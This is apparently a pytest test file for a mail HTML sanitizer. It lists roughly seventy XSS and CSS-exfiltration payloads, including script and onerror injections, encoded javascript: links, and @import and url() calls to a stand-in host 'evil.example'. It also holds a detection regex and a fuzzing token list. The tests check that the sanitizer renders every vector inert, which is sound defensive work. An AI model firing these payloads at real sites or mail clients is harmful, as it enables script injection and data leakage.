"""T-SEC-04 (unit level): the mail HTML sanitizer. Every hostile vector must come out inert,
while ordinary mail (tables, inline layout styles, Arabic text) keeps its structure."""

# ruff: noqa: RUF001  (Arabic sample text on purpose)
from __future__ import annotations

import re
from html.parser import HTMLParser

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from mailhub.domain.sanitize import (
    PLACEHOLDER_IMAGE,
    linkify,
    safe_link,
    sanitize_html,
    sanitize_style,
)

PNG_DATA = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk"

# Things that must never appear in sanitizer output (lower-cased check).
_ACTIVE = re.compile(
    r"<\s*(script|iframe|object|embed|form|base|meta|link|svg|math|style|input|button|textarea"
    r"|frame|applet|template)\b"
    r"|\son[a-z]+\s*="
    r"|javascript:|vbscript:|livescript:|expression\s*\(|behavior\s*:|-moz-binding|@import"
    r"|srcset|data:text|formaction|http-equiv",
    re.I,
)

XSS_VECTORS = [
    "<script>alert(1)</script>",
    "<SCRIPT SRC=http://evil.example/x.js></SCRIPT>",
    "<ScRiPt>alert(1)</sCrIpT>",
    "<scr<script>ipt>alert(1)</script>",
    "<script>alert(1)",  # unterminated
    "<img src=x onerror=alert(1)>",
    "<IMG SRC=x OnErRoR=alert(1)>",
    "<img src=x onerror\n=alert(1)>",
    '<img src="javascript:alert(1)">',
    "<img src=`javascript:alert(1)`>",
    '<img """><script>alert(1)</script>">',
    "<svg onload=alert(1)>",
    "<svg><script>alert(1)</script></svg>",
    "<svg><a xlink:href='javascript:alert(1)'><text>x</text></a></svg>",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    '<a href="javascript:alert(1)">x</a>',
    '<a href="JaVaScRiPt:alert(1)">x</a>',
    '<a href="jav&#x09;ascript:alert(1)">x</a>',
    '<a href="jav&#09;ascript:alert(1)">x</a>',
    '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a>',
    '<a href="&#x6A;avascript:alert(1)">x</a>',
    '<a href=" javascript:alert(1)">x</a>',
    '<a href="java\nscript:alert(1)">x</a>',
    '<a href="\x01javascript:alert(1)">x</a>',
    '<a href="vbscript:msgbox(1)">x</a>',
    '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
    '<img src="data:text/html,<script>alert(1)</script>">',
    '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">',
    '<div style="width: expression(alert(1))">x</div>',
    '<div style="width: exp/**/ression(alert(1))">x</div>',
    '<div style="width: expr\\65 ssion(alert(1))">x</div>',
    '<div style="behavior: url(x.htc)">x</div>',
    '<div style="-moz-binding: url(http://evil.example/x.xml#x)">x</div>',
    '<div style="background:url(javascript:alert(1))">x</div>',
    '<div style="background-image: url(&quot;javascript:alert(1)&quot;)">x</div>',
    "<style>@import 'http://evil.example/x.css';</style>",
    "<style>@import url(http://evil.example/x.css);</style>",
    "<style>body{background:url(http://evil.example/leak)}</style>",
    "<style>input[value^=a]{background:url(http://evil.example/a)}</style>",
    "<style>p{color:red}</style><style>@\\69mport url(http://evil.example)</style>",
    "<style></style><img src=x onerror=alert(1)></style>",
    '<meta http-equiv="refresh" content="0;url=http://evil.example/">',
    '<base href="http://evil.example/">',
    '<link rel="stylesheet" href="http://evil.example/x.css">',
    '<form action="http://evil.example/"><input name="pw"><button>Go</button></form>',
    '<button formaction="javascript:alert(1)">x</button>',
    '<iframe src="http://evil.example/"></iframe>',
    '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    '<object data="http://evil.example/x.swf"></object>',
    '<embed src="http://evil.example/x.swf">',
    '<img srcset="http://evil.example/a.png 1x" src="cid:x">',
    '<picture><source srcset="http://evil.example/a.png"><img></picture>',
    '<video poster="http://evil.example/p.png"><source src="http://evil.example/v.mp4"></video>',
    '<body onload="alert(1)">x</body>',
    '<div onmouseover="alert(1)">x</div>',
    '<details open ontoggle="alert(1)">x</details>',
    "<!--<img src=x onerror=alert(1)>-->",
    "<![CDATA[<script>alert(1)</script>]]>",
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
    '<table background="javascript:alert(1)"><tr><td>x</td></tr></table>',
    "<a href='http://ok.example/' onclick='alert(1)'>x</a>",
    '<p>"><script>alert(1)</script></p>',
    "<<script>script>alert(1)<</script>/script>",
    "<img src=x:alert(1) onerror=eval(src)>",
    "<div style=\"background:url('http://evil.example/') \">x</div>",
    '<div style="list-style-image: url(http://evil.example/)">x</div>',
    "<div style=\"background-image: image-set('http://evil.example/a.png' 1x)\">x</div>",
    '<div style="--x: url(http://evil.example/)">x</div>',
]


@pytest.mark.parametrize("vector", XSS_VECTORS)
def test_t_sec_04_xss_vector_is_inert(vector: str) -> None:
    out = sanitize_html(vector)
    assert not _ACTIVE.search(out.html), out.html
    assert not _ACTIVE.search(out.css), out.css
    assert "evil.example" not in out.html + out.css
    # No URL attribute keeps a non-allowed scheme
    for url in re.findall(r'(?:href|src|background)="([^"]*)"', out.html):
        assert url.startswith(("http://ok.example", "data:image/", "mailto:")), url


def test_t_sec_04_script_text_never_executes_and_is_dropped() -> None:
    out = sanitize_html("<p>before</p><script>alert('x')</script><p>after</p>")
    assert out.html == "<p>before</p><p>after</p>"


def test_t_sec_04_links_get_noopener_and_new_tab() -> None:
    out = sanitize_html('<a href="https://example.org/a?b=1&amp;c=2">x</a>')
    assert 'href="https://example.org/a?b=1&amp;c=2"' in out.html
    assert 'rel="noopener noreferrer"' in out.html
    assert 'target="_blank"' in out.html


def test_t_sec_04_mailto_kept_relative_dropped() -> None:
    out = sanitize_html('<a href="mailto:a@b.example">m</a><a href="/ui/x">r</a><a href="#t">t</a>')
    assert 'href="mailto:a@b.example"' in out.html
    assert "/ui/x" not in out.html and "#t" not in out.html


def test_t_sec_04_remote_images_blocked_until_allowed() -> None:
    html = (
        '<img src="https://track.example/pixel.gif" width="1" height="1">'
        '<img src="http://cdn.example/logo.png" alt="Logo">'
        '<table><tr><td background="https://cdn.example/bg.png">x</td></tr></table>'
        '<div style="background: url(https://cdn.example/bg2.png) no-repeat">y</div>'
    )
    blocked = sanitize_html(html)
    assert "track.example" not in blocked.html and "cdn.example" not in blocked.html
    assert blocked.html.count(PLACEHOLDER_IMAGE) == 2  # the two <img>
    assert blocked.remote_blocked == 4
    assert 'alt="Logo"' in blocked.html
    assert "no-repeat" in blocked.html  # the rest of the declaration survives

    allowed = sanitize_html(html, allow_remote=True)
    assert 'src="https://track.example/pixel.gif"' in allowed.html
    assert "https://cdn.example/bg2.png" in allowed.html
    assert allowed.remote_blocked == 0 and allowed.remote_allowed == 4


def test_t_sec_04_css_exfiltration_in_style_blocks() -> None:
    css = (
        "@import url(http://evil.example/a.css);\n"
        "@font-face { font-family: x; src: url(http://evil.example/f.woff) }\n"
        "p { color: red; background: url(http://evil.example/leak) }\n"
        "@media (max-width: 600px) { td { width: 100% !important } }\n"
        "a { behavior: url(x.htc); color: blue }\n"
    )
    out = sanitize_html(f"<style>{css}</style><p>x</p>")
    assert "evil.example" not in out.css
    assert "@import" not in out.css and "font-face" not in out.css and "behavior" not in out.css
    assert "p { color: red; background: none }" in out.css
    assert "@media (max-width: 600px)" in out.css and "width: 100% !important" in out.css
    assert "a { color: blue }" in out.css
    assert out.remote_blocked == 1
    assert "<" not in out.css


def test_t_sec_04_css_closing_style_tag_cannot_break_out() -> None:
    out = sanitize_html("<style>p{color:red}</style ><p>x</p>")
    assert "<" not in out.css
    out = sanitize_html("<style>p{font-family:'</style><script>alert(1)</script>'}</style>")
    assert "<" not in out.css and "script" not in out.html


def test_t_sec_04_style_attribute_keeps_layout() -> None:
    assert sanitize_style("color:#333; padding: 4px 8px; font-family: 'Segoe UI', Arial") == (
        "color: #333; padding: 4px 8px; font-family: 'Segoe UI', Arial"
    )
    assert (
        sanitize_style("position:fixed; top:0; z-index: 9") == "position: fixed; top: 0; z-index: 9"
    )
    assert sanitize_style("color:red; unknown-prop: 1; --custom: 2") == "color: red"
    assert sanitize_style("background:url(data:image/png;base64,AAAA)") == (
        'background: url("data:image/png;base64,AAAA")'
    )


def test_t_sec_04_inline_data_images_and_cid() -> None:
    out = sanitize_html(f'<img src="{PNG_DATA}">')
    assert f'src="{PNG_DATA}"' in out.html

    seen: list[str] = []

    def resolve(cid: str) -> str | None:
        seen.append(cid)
        return PNG_DATA if cid == "logo@x" else None

    out = sanitize_html('<img src="cid:logo@x"><img src="cid:missing@x">', resolve_cid=resolve)
    assert out.html.count(PNG_DATA) == 1 and out.html.count(PLACEHOLDER_IMAGE) == 1
    assert seen == ["logo@x", "missing@x"]
    assert out.remote_blocked == 0


def test_t_sec_04_cid_resolver_cannot_inject_other_schemes() -> None:
    out = sanitize_html('<img src="cid:a">', resolve_cid=lambda _: "javascript:alert(1)")
    assert "javascript" not in out.html


def test_t_sec_04_benign_mail_keeps_structure() -> None:
    html = """
    <html><head><title>Newsletter</title><style>.c { color: #555 }</style></head>
    <body>
    <table width="600" cellpadding="0" cellspacing="0" border="0" align="center" bgcolor="#ffffff">
      <tr><td style="padding: 16px; font-size: 14px; line-height: 20px" class="c">
        <h1 style="margin:0">Hello</h1>
        <p>First <b>bold</b> <i>italic</i> <a href="https://example.org">link</a></p>
        <ul><li>one</li><li>two</li></ul>
        <blockquote>quoted</blockquote>
      </td></tr>
    </table>
    </body></html>
    """
    out = sanitize_html(html)
    for fragment in (
        "<table",
        'width="600"',
        'cellpadding="0"',
        'bgcolor="#ffffff"',
        "<tbody><tr><td",
        'style="padding: 16px; font-size: 14px; line-height: 20px"',
        'class="c"',
        '<h1 style="margin: 0">Hello</h1>',
        "<b>bold</b>",
        "<li>one</li>",
        "<blockquote>quoted</blockquote>",
    ):
        assert fragment in out.html, fragment
    assert "Newsletter" not in out.html  # <title> text is not body text
    assert ".c { color: #555 }" in out.css
    assert out.remote_blocked == 0


def test_t_sec_04_arabic_text_and_direction_preserved() -> None:
    html = '<div dir="rtl" lang="ar"><p>مرحبا بالعالم، هذا اختبار. (test 123)</p></div>'
    out = sanitize_html(html)
    assert out.html == html


def test_t_sec_04_huge_and_malformed_input_does_not_crash() -> None:
    out = sanitize_html("<div>" * 5000 + "x" + "<p style='color:red" * 100)
    assert "x" in out.html
    assert sanitize_html("").html == ""
    out = sanitize_html("<style>" + "p{" * 2000 + "</style>")
    assert "<" not in out.css


def test_t_sec_04_safe_link() -> None:
    assert safe_link("https://example.org/x") == "https://example.org/x"
    assert safe_link("mailto:a@example.org") == "mailto:a@example.org"
    for bad in (
        "javascript:alert(1)",
        "java\tscript:x",
        "/relative",
        "data:text/html,x",
        "ftp://x",
    ):
        assert safe_link(bad) is None


def test_t_sec_04_plain_text_linkify() -> None:
    paras = linkify(
        "See https://example.org/a?x=1, and <script>.\n\nمرحبا javascript:alert(1)\r\nend"
    )
    assert len(paras) == 2
    first = paras[0]
    assert [s.href for s in first if s.href] == ["https://example.org/a?x=1"]
    assert "".join(s.text for s in first) == "See https://example.org/a?x=1, and <script>."
    assert all(s.href is None for s in paras[1])  # javascript: is never a link
    assert "".join(s.text for s in paras[1]) == "مرحبا javascript:alert(1)\nend"


_TOKENS = [
    "<",
    ">",
    "</",
    "/>",
    '"',
    "'",
    "=",
    " ",
    "\t",
    "&#x09;",
    "&#106;",
    "&lt;",
    "script",
    "img",
    "a",
    "svg",
    "style",
    "iframe",
    "src",
    "href",
    "onerror",
    "onload",
    "javascript:",
    "java",
    "script:",
    "alert(1)",
    "http://evil.example/x",
    "url(",
    ")",
    "expression(",
    "@import",
    "<!--",
    "-->",
    "<![CDATA[",
    "]]>",
    "<p>",
    "<div style=",
    "background:",
    "x",
]


class _Collect(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.found: list[tuple[str, list[tuple[str, str | None]]]] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self.found.append((tag, attrs))


def _parsed(markup: str) -> list[tuple[str, list[tuple[str, str | None]]]]:
    p = _Collect()
    p.feed(markup)
    p.close()
    return p.found


@given(st.lists(st.sampled_from(_TOKENS), max_size=60))
@settings(max_examples=400, deadline=None)
def test_t_sec_04_property_random_token_soup_is_inert(tokens: list[str]) -> None:
    out = sanitize_html("".join(tokens))
    for tag, attrs in _parsed(out.html):
        assert tag not in ("script", "svg", "iframe", "style", "form", "meta", "base", "link")
        for name, value in attrs:
            assert not name.startswith("on"), (tag, attrs)
            if name == "href":
                assert (value or "").startswith(("http://", "https://", "mailto:")), value
            elif name in ("src", "background"):  # images: never remote while blocked
                assert (value or "").startswith("data:image/"), value
            elif name == "style":
                assert "url(http" not in (value or "").replace('"', "")
                assert "expression" not in (value or "")
    assert "javascript:" not in out.css.lower() and "evil.example" not in out.css
    assert "<" not in out.css
